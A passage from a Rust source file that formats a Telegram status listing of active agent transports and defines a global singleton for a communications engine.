        HttpTransport::new(base_url, profile)
    }

    /// List all active transports for Telegram
    pub async fn to_telegram_status(&self) -> String {
        let transports = self.transports.read().await;
        if transports.is_empty() {
            return " No active transports".to_string();
        }

        let mut output = format!(" Active Transports ({}) \n\n", transports.len());
        for (agent_id, transport) in transports.iter() {
            let healthy = if transport.is_healthy().await { "" } else { "" };
            output.push_str(&format!(
                "{} [{}]  {}\n",
                healthy,
                &agent_id[..8.min(agent_id.len())],
                transport.transport_type(),
            ));
        }
        output
    }
}

// 
// GLOBAL SINGLETON
// 

use once_cell::sync::Lazy;

/// Global comms engine instance
pub static GLOBAL_COMMS_ENGINE: Lazy<Arc<RwLock<CommsEngine>>> = Lazy::new(|| {
    Arc::new(RwLock::new(CommsEngine::new()))
});

/// Convenience function to get the global comms engine
pub fn comms_engine() -> Arc<RwLock<CommsEngine>> {
    GLOBAL_COMMS_ENGINE.clone()
}
